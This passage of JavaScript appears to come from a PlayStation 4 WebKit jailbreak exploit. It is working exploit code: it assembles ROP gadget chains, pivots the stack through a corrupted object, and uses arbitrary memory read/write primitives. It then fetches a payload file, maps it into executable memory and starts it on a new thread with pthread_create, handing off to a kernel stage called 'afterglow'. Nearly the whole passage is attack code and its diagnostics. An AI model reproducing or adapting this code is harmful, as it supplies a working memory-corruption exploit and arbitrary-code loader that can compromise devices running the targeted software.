    // Build the chain up front, so that inside the window there is nothing
    // left but one store, one pointer and the trigger. Assembling the 1512
    // slots costs milliseconds, and those milliseconds fall inside it.
    function prepareMany(calls) {
      const c = M, RET = G.POP_RDI_RET.add32(1);
      const insts = [];
      for (let k = 0; k < calls.length; ++k) {
        const args = calls[k][1];
        for (let i = 0; i < args.length; ++i) { insts.push(argGadget[i]); insts.push(args[i]); }
        insts.push(calls[k][0]);
        if ((args.length * 2 + 1) % 2 === 1) insts.push(RET);
      }
      insts.push(G.POP_RDI_RET);
      insts.push(c.F);
      insts.push(G.MOV_RDI_RAX_RET);
      insts.push(G.POP_RAX_RET);
      insts.push(JSVALUE_UNDEFINED);
      insts.push(G.LEAVE_RET);
      let at = 0x2000 - 8 * insts.length;
      if (at < 0x40) throw new Error("prepareMany: " + calls.length + " does not fit");
      if (((c.K.low + at) & 0xf) !== 0) at -= 8;
      const bytes = new Uint8Array(8 * insts.length);
      const bdv = new DataView(bytes.buffer);
      for (let i = 0; i < insts.length; ++i) put(bdv, 8 * i, insts[i]);
      keepAlive.push(bytes, bdv);
      return { bytes: bytes, at: at, sp: c.K.add32(at) };
    }

    function runPrepared(prep) {
      const c = M;
      c.frameU8.fill(0);
      c.stackU8.set(prep.bytes, prep.at);
      put(c.pivotDv, off.pivot_view_sp, prep.sp);
      const saved = p.read8(pivotCell);
      p.write8(pivotCell, M.S);
      Math.expm1(pivotObj);
      p.write8(pivotCell, saved);
      return {
        lo: M.frameDv.getUint32(0, true),
        hi: M.frameDv.getUint32(4, true),
        i32: M.frameDv.getUint32(0, true) | 0,
      };
    }
    const sc = (num, ...a) => callAddr(stubAddr.get(num), a);
    closeFd = (fd) => sc(SYS.close, fd).i32;
    function errno() {
      const r = callAddr(errorFn, []);
      const a = new int64(r.lo, r.hi);
      return a.hi === 0 && a.low === 0 ? -1 : p.read4(a) | 0;
    }
    async function relaunchPayload() {
      let blob = null;
      try {
        const r = await fetch(PAYLOAD_FILE);
        if (r.ok) blob = new Uint8Array(await r.arrayBuffer());
      } catch (e) {}
      if (!blob || blob[0] !== 0xe9) {
        mark("JB-RELAUNCH", "file=" + PAYLOAD_FILE + " blob=unusable");
        return;
      }
      const sz = (blob.length + 0x3fff) & ~0x3fff;
      const m = sc(SYS.mmap, 0, sz, 7, 0x1002, -1, 0);
      const entry = new int64(m.lo, m.hi);
      if (m.i32 === -1 || entry.hi >>> 0 === 0) {
        mark("JB-RELAUNCH", "mmap failed err=" + errno());
        return;
      }
      for (let o = 0; o < blob.length; o += 8) {
        let lo = 0,
          hi = 0;
        for (let k = 0; k < 4; k++) lo |= (blob[o + k] || 0) << (8 * k);
        for (let k = 0; k < 4; k++) hi |= (blob[o + 4 + k] || 0) << (8 * k);
        p.write8(entry.add32(o), new int64(lo >>> 0, hi >>> 0));
      }
      let bad = -1;
      for (let o = 0; o < blob.length && bad < 0; o++)
        if (p.read1(entry.add32(o)) !== blob[o]) bad = o;
      if (bad >= 0) {
        mark("JB-RELAUNCH", "copy MISMATCH@0x" + bad.toString(16));
        return;
      }
      const fn = p.read8(webkitBase.add32(off.wk___imp_pthread_create));
      const expect = libkernelBase.add32(off.k_pthread_create);
      if (fn.low !== expect.low || fn.hi !== expect.hi) {
        mark("JB-RELAUNCH", "pthread_create got=" + fn + " want=" + expect);
        return;
      }
      const thr = new ArrayBuffer(8);
      keepAlive.push(thr);
      new Uint8Array(thr).fill(0);
      const rc = callAddr(expect, [bufAddr(thr), 0, entry, 0]).i32;
      const tdv = new DataView(thr);
      const handle = new int64(tdv.getUint32(0, true), tdv.getUint32(4, true));
      payloadRunning = rc === 0 && handle.hi >>> 0 > 0;
      check(
        "JB-RELAUNCH",
        payloadRunning,
        "file=" +
          PAYLOAD_FILE +
          " bytes=" +
          blob.length +
          " pthread_create=" +
          rc +
          " handle=" +
          handle,
      );
    }

    if (params.get("afterglow")) {
      /* afterglow-g.js is now a static import at the top of this file so the
         browser's module loader resolves it at page-load time -- before any
         exploit code runs and before the heap is stressed by addrof attempts.
         The dynamic await import() that was here hung the PS4's WebKit after
         the exploit setup trashed the C++ networking layer. */
      mark("AG-HANDOFF", "afterglow module pre-loaded, handing off");
      let agOk = false;
      try {
        // V9: p39 is preloaded before the primitive begins. Do not fetch it
        // dynamically after memory manipulation: the PS4 network stack may hang.
        const ag = (params.get("afterglow") === "probe" && params.get("p39") === "1")
          ? globalThis.__bdPreloadedP39 : afterglowModule;
        if (!ag || typeof ag.probeAfterglow !== "function") {
          throw new Error("P39_NOT_PRELOADED: stop before running probe");
        }
        if (params.get("afterglow") === "probe" && params.get("p39") === "1") {
          mark("P39-PRELOADED", "upstream p39 module selected; kernel R/W NOT VERIFIED");
        }
        // Exactly what afterglow reaches for, counted rather than guessed.
        const agCtx = {
          p: p, callAddr: callAddr, bufAddr: bufAddr, errno: errno,
          params: params, keepAlive: keepAlive, mark: mark, state: state,
          libkernelBase: libkernelBase, webkitBase: webkitBase,
          stubAddr: stubAddr, off: off,
          prepareMany: prepareMany, runPrepared: runPrepared,
        };
        if (params.get("afterglow") === "probe") {
          mark("AG-PROBE-START", "calling probeAfterglow; diagnostic only");
          const probeResult = await ag.probeAfterglow(agCtx);
          mark("AG-PROBE-RETURN", "returned=" + String(probeResult) + "; kernel R/W NOT VERIFIED");
          agOk = false; // A diagnostic return must never be shown as exploit success.
        } else {
          agOk = await ag.runAfterglow(agCtx);
          if (!agOk) mark("AG-RESULT", "afterglow returned false");
        }
      } catch (agError) {
        mark("AG-FAIL", agError && agError.message ? agError.message : String(agError));
      }
      allDone = true;
      finishUI(!!agOk);
      // Swap the address out. The browser restores the last one after a
      // reload, and an enabler that restarts SceShellUI causes exactly that
      // reload -- so the last address must not be the one that runs the
      // exploit again. Relative, so it lands on this folder's landing page
      // however the files are served -- under a host's subdirectory just as
      // well as at a root. The marker tells that page to hold its autostart;
      // without it the restored landing page would count down and run the
      // whole chain a second time on an already patched kernel.
      try {
        history.replaceState(null, "", "blackdiamond-clean-core-v1.html?afterglow=done");
      } catch (e) {}
      // Stop here. Without this the host's own chain would still run
      // afterwards -- afterglow IS the kernel stage, not a prelude to one.
      return;
    }
    mark("JB-END", "afterglow is the kernel stage -- without afterglow= nothing runs here");
    allDone = true;
    try { if (mainArmed && mainMf && mainOrig && p) { p.write8(mainMf, mainOrig); mainArmed = false; } } catch (e) {}
    try { finishUI(false); } catch (e) {}
  } catch (eOuter) {
    try {
      const message = (eOuter && eOuter.message) || String(eOuter);
      mark("JB-THREW", message);
      if (params.get("afterglow") === "probe" && params.get("p39") === "1") {
        const reason = /attempt-ceiling/i.test(message) ? "WEBKIT_ATTEMPT_CEILING" :
          /memory|allocation|out.of.memory|quota/i.test(message) ? "POSSIBLE_MEMORY_PRESSURE" :
          /network|fetch|import|module/i.test(message) ? "MODULE_OR_NETWORK_FAILURE" :
          "WEBKIT_OR_PROBE_EXCEPTION";
        mark("P39-STOP-REASON", reason + "; kernel R/W NOT VERIFIED");
      }
    } catch (e) {}
    try { clearInterval(watchdog); } catch (e) {}
    // Put it on the television. A failure in the WebKit stage touched
    // NOTHING -- no apm unit spent, no kernel byte written. Reopening the
    // browser is enough; rebooting the console would waste a cycle.
    showRetry();
  }
})();
